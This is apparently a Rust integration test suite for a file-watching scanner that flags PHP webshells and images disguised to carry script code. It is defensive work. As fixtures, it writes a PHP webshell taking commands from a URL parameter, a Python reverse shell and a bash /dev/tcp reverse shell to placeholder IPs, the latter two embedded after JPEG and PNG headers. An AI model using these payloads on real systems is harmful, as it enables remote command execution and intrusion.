//! End-to-end watcher test using a temporary directory and JSONL log.

use std::fs;
use std::path::{Path, PathBuf};
use std::process::{Child, Command, Stdio};
use std::thread;
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

// Create a unique temp directory for one test.
fn temp_dir(label: &str) -> PathBuf {
    // Use pid + nanos to avoid collisions between parallel test runs.
    let nanos = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .expect("time")
        .as_nanos();
    let dir = std::env::temp_dir().join(format!(
        "rustwatch-it-{label}-{}-{nanos}",
        std::process::id()
    ));
    fs::create_dir_all(&dir).expect("create temp dir");
    dir
}

// Wait for a condition or fail after a short timeout.
fn wait_until(timeout: Duration, mut condition: impl FnMut() -> bool) -> bool {
    // Poll at 25ms intervals for up to timeout.
    let start = Instant::now();
    while start.elapsed() < timeout {
        if condition() {
            return true;
        }
        thread::sleep(Duration::from_millis(25));
    }
    condition()
}

// Kill child process and wait so resources are released.
fn stop_child(mut child: Child) {
    // Ignore errors if the child already exited.
    let _ = child.kill();
    let _ = child.wait();
}

// Path string helper for assertions.
fn pstr(path: &Path) -> String {
    path.to_string_lossy().to_string()
}

#[test]
fn watches_creates_renames_and_polyglot_images() {
    // Prepare watched directory, log path, and unique config.
    let root = temp_dir("root");
    let watched = root.join("watched");
    fs::create_dir_all(&watched).expect("watched dir");
    let log_path = root.join("events.jsonl");
    let config_path = root.join("config.json");
    let config = format!(
        r#"{{
          "watch": [{{
            "path": "{}",
            "recursive": true,
            "match_extensions": ["php"],
            "match_names": [".user.ini"],
            "inspect_new_file_contents": true,
            "scanners": ["php"]
          }}],
          "log_file": "{}",
          "max_scan_bytes": 1048576
        }}"#,
        watched.display(),
        log_path.display()
    );
    fs::write(&config_path, config).expect("write config");

    // Spawn the compiled binary from Cargo's integration test env var.
    let child = Command::new(env!("CARGO_BIN_EXE_rustwatch"))
        .arg("--config")
        .arg(&config_path)
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .expect("spawn rustwatch");

    // Give the child time to register inotify watches.
    let ready = wait_until(Duration::from_secs(2), || log_path.exists());
    assert!(ready, "log file should be created at startup");
    thread::sleep(Duration::from_millis(300));

    // Create a PHP filename with standard open tag.
    let php_file = watched.join("shell.php");
    fs::write(&php_file, b"<?php echo 1;").expect("write php");

    // Create a disguised PHP polyglot image (no PHP extension).
    let polyglot = watched.join("photo.jpg");
    let mut jpeg = vec![0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10];
    jpeg.extend_from_slice(b"<?php system($_GET['c']); ?>");
    fs::write(&polyglot, jpeg).expect("write polyglot");

    // Create a benign image; it must not produce an event.
    let benign = watched.join("normal.jpg");
    fs::write(&benign, [0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x11]).expect("write benign");

    // Create a non-PHP file then rename it to .php (move-in detection).
    let tmp = watched.join("draft.txt");
    let renamed = watched.join("renamed.php");
    fs::write(&tmp, b"plain text").expect("write tmp");
    fs::rename(&tmp, &renamed).expect("rename to php");

    // Wait for the four expected events: shell filename/content, polyglot content, rename filename.
    let expected = 4;
    let got_events = wait_until(Duration::from_secs(4), || {
        fs::read_to_string(&log_path)
            .map(|text| text.lines().count() >= expected)
            .unwrap_or(false)
    });
    thread::sleep(Duration::from_millis(150));
    let text = fs::read_to_string(&log_path).unwrap_or_default();
    stop_child(child);

    // Parse every logged event and assert expected paths/reasons.
    let events: Vec<serde_json::Value> = text
        .lines()
        .map(|line| serde_json::from_str(line).expect("valid json line"))
        .collect();
    assert!(
        got_events,
        "expected at least {expected} events, got {}",
        events.len()
    );
    assert_eq!(events.len(), expected, "unexpected extra events logged");

    // shell.php produces filename_match + content_match.
    assert!(events.iter().any(|e| {
        e["event"] == "filename_match"
            && e["path"] == pstr(&php_file)
            && e["reasons"][0] == "extension:php"
    }));
    assert!(events.iter().any(|e| {
        e["event"] == "content_match"
            && e["path"] == pstr(&php_file)
            && e["reasons"]
                .as_array()
                .unwrap()
                .iter()
                .any(|r| r == "php:php_open_tag")
    }));

    // photo.jpg produces content_match with polyglot + PHP + dangerous token.
    assert!(events.iter().any(|e| {
        e["event"] == "content_match"
            && e["path"] == pstr(&polyglot)
            && e["magic"] == "jpeg"
            && e["reasons"]
                .as_array()
                .unwrap()
                .iter()
                .any(|r| r == "php:image_polyglot")
            && e["reasons"]
                .as_array()
                .unwrap()
                .iter()
                .any(|r| r == "php:php_open_tag")
            && e["reasons"]
                .as_array()
                .unwrap()
                .iter()
                .any(|r| r == "php:dangerous_php_token:system")
    }));

    // Renamed file triggers the php filename match.
    assert!(events
        .iter()
        .any(|e| { e["event"] == "filename_match" && e["path"] == pstr(&renamed) }));

    // Benign image is never logged.
    assert!(!events.iter().any(|e| e["path"] == pstr(&benign)));

    // Cleanup temp workspace.
    fs::remove_dir_all(root).ok();
}

#[test]
fn watches_modifications_of_existing_files() {
    // Prepare watched directory with an existing php file before watcher starts.
    let root = temp_dir("modified");
    let watched = root.join("watched");
    fs::create_dir_all(&watched).expect("watched dir");
    let existing = watched.join("existing.php");
    fs::write(&existing, "plain text").expect("seed existing file");
    let log_path = root.join("events.jsonl");
    let config_path = root.join("config.json");
    let config = format!(
        r#"{{
          "watch": [{{
            "path": "{}",
            "match_extensions": ["php"],
            "watch_modifications": true,
            "inspect_new_file_contents": false,
            "inspect_modified_file_contents": true,
            "scanners": ["php"]
          }}],
          "log_file": "{}",
          "max_scan_bytes": 1048576
        }}"#,
        watched.display(),
        log_path.display()
    );
    fs::write(&config_path, config).expect("write config");

    // Spawn watcher and wait for initial watches.
    let child = Command::new(env!("CARGO_BIN_EXE_rustwatch"))
        .arg("--config")
        .arg(&config_path)
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .expect("spawn rustwatch");
    assert!(wait_until(Duration::from_secs(2), || log_path.exists()));
    thread::sleep(Duration::from_millis(300));

    // Modify the existing file in place with a short-echo PHP payload.
    fs::write(&existing, "<?= system($_GET['x']) ?>").expect("modify existing");

    // Expect file_modified plus content_match events.
    let got_events = wait_until(Duration::from_secs(4), || {
        fs::read_to_string(&log_path)
            .map(|text| text.lines().count() >= 2)
            .unwrap_or(false)
    });
    thread::sleep(Duration::from_millis(100));
    let text = fs::read_to_string(&log_path).unwrap_or_default();
    stop_child(child);

    // Parse events and verify modification alert + content scan findings.
    let events: Vec<serde_json::Value> = text
        .lines()
        .map(|line| serde_json::from_str(line).expect("valid json line"))
        .collect();
    assert!(
        got_events,
        "expected modification events, got {}",
        events.len()
    );
    assert!(events.iter().any(|e| {
        e["event"] == "file_modified"
            && e["path"] == pstr(&existing)
            && e["reasons"][0] == "extension:php"
    }));
    assert!(events.iter().any(|e| {
        e["event"] == "content_match"
            && e["path"] == pstr(&existing)
            && e["reasons"]
                .as_array()
                .unwrap()
                .iter()
                .any(|r| r == "php:php_short_echo")
            && e["reasons"]
                .as_array()
                .unwrap()
                .iter()
                .any(|r| r == "php:dangerous_php_token:system")
    }));

    // Cleanup temp workspace.
    fs::remove_dir_all(root).ok();
}

#[test]
fn catches_code_added_after_empty_php_file_creation() {
    // Recreate the reported scenario: create empty php, then add code later.
    let root = temp_dir("empty-then-code");
    let watched = root.join("watched");
    fs::create_dir_all(&watched).expect("watched dir");
    let log_path = root.join("events.jsonl");
    let config_path = root.join("config.json");
    let config = format!(
        r#"{{
          "watch": [{{
            "path": "{}",
            "match_extensions": ["php"],
            "inspect_new_file_contents": true,
            "watch_modifications": true,
            "inspect_modified_file_contents": true,
            "scanners": ["php"]
          }}],
          "log_file": "{}",
          "max_scan_bytes": 1048576
        }}"#,
        watched.display(),
        log_path.display()
    );
    fs::write(&config_path, config).expect("write config");

    // Start watcher and wait for watches to register.
    let child = Command::new(env!("CARGO_BIN_EXE_rustwatch"))
        .arg("--config")
        .arg(&config_path)
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .expect("spawn rustwatch");
    assert!(wait_until(Duration::from_secs(2), || log_path.exists()));
    thread::sleep(Duration::from_millis(300));

    // Create empty php file: expect one filename_match event.
    let file = watched.join("test.php");
    fs::write(&file, b"").expect("create empty php");
    assert!(wait_until(Duration::from_secs(3), || {
        fs::read_to_string(&log_path)
            .map(|t| t.lines().count() >= 1)
            .unwrap_or(false)
    }));

    // Add executable PHP code in a later write: expect modified + content events.
    fs::write(&file, b"<?php system($_GET['c']); ?>").expect("add code");
    let got = wait_until(Duration::from_secs(4), || {
        fs::read_to_string(&log_path)
            .map(|t| t.lines().count() >= 3)
            .unwrap_or(false)
    });
    thread::sleep(Duration::from_millis(100));
    let text = fs::read_to_string(&log_path).unwrap_or_default();
    stop_child(child);

    // Verify modification and content findings were logged.
    let events: Vec<serde_json::Value> = text
        .lines()
        .map(|line| serde_json::from_str(line).expect("valid json line"))
        .collect();
    assert!(got, "expected 3 events, got {}", events.len());
    assert!(events
        .iter()
        .any(|e| { e["event"] == "filename_match" && e["path"] == pstr(&file) }));
    assert!(events
        .iter()
        .any(|e| { e["event"] == "file_modified" && e["path"] == pstr(&file) }));
    assert!(events.iter().any(|e| {
        e["event"] == "content_match"
            && e["path"] == pstr(&file)
            && e["reasons"]
                .as_array()
                .unwrap()
                .iter()
                .any(|r| r == "php:php_open_tag")
    }));

    // Cleanup temp workspace.
    fs::remove_dir_all(root).ok();
}

#[test]
fn detects_python_and_shell_polyglot_images() {
    // Prepare watched directory for Python/shell scanner pipeline test.
    let root = temp_dir("py-sh");
    let watched = root.join("watched");
    fs::create_dir_all(&watched).expect("watched dir");
    let log_path = root.join("events.jsonl");
    let config_path = root.join("config.json");
    let config = format!(
        r#"{{
          "watch": [{{
            "path": "{}",
            "inspect_new_file_contents": true,
            "scanners": ["php", "python", "shell"]
          }}],
          "log_file": "{}",
          "max_scan_bytes": 1048576
        }}"#,
        watched.display(),
        log_path.display()
    );
    fs::write(&config_path, config).expect("write config");

    // Start watcher and wait for log/watches readiness.
    let child = Command::new(env!("CARGO_BIN_EXE_rustwatch"))
        .arg("--config")
        .arg(&config_path)
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .expect("spawn rustwatch");
    assert!(wait_until(Duration::from_secs(2), || log_path.exists()));
    thread::sleep(Duration::from_millis(300));

    // JPEG containing a Python reverse shell payload.
    let py_file = watched.join("looks_like_photo.jpg");
    let mut jpeg = vec![0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10];
    jpeg.extend_from_slice(b"\nimport socket,subprocess,os;s=socket.socket();s.connect(('1.2.3.4',4444));os.dup2(s.fileno(),0);subprocess.call(['/bin/sh','-i'])\n");
    fs::write(&py_file, jpeg).expect("write python polyglot");

    // PNG containing a shell reverse shell payload.
    let sh_file = watched.join("looks_like_image.png");
    let mut png = b"\x89PNG\r\n\x1a\n".to_vec();
    png.extend_from_slice(b"\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n");
    fs::write(&sh_file, png).expect("write shell polyglot");

    // Wait for two content events, then stop.
    let got = wait_until(Duration::from_secs(4), || {
        fs::read_to_string(&log_path)
            .map(|t| t.lines().count() >= 2)
            .unwrap_or(false)
    });
    thread::sleep(Duration::from_millis(100));
    let text = fs::read_to_string(&log_path).unwrap_or_default();
    stop_child(child);

    // Verify Python and shell findings plus polyglot flags.
    let events: Vec<serde_json::Value> = text
        .lines()
        .map(|line| serde_json::from_str(line).expect("valid json line"))
        .collect();
    assert!(got, "expected 2 events, got {}", events.len());
    assert!(events.iter().any(|e| {
        e["path"] == pstr(&py_file)
            && e["magic"] == "jpeg"
            && e["reasons"]
                .as_array()
                .unwrap()
                .iter()
                .any(|r| r == "python:python_code")
            && e["reasons"]
                .as_array()
                .unwrap()
                .iter()
                .any(|r| r == "python:image_polyglot")
    }));
    assert!(events.iter().any(|e| {
        e["path"] == pstr(&sh_file)
            && e["magic"] == "png"
            && e["reasons"]
                .as_array()
                .unwrap()
                .iter()
                .any(|r| r == "shell:shell_code")
            && e["reasons"]
                .as_array()
                .unwrap()
                .iter()
                .any(|r| r == "shell:image_polyglot")
    }));

    // Cleanup temp workspace.
    fs::remove_dir_all(root).ok();
}
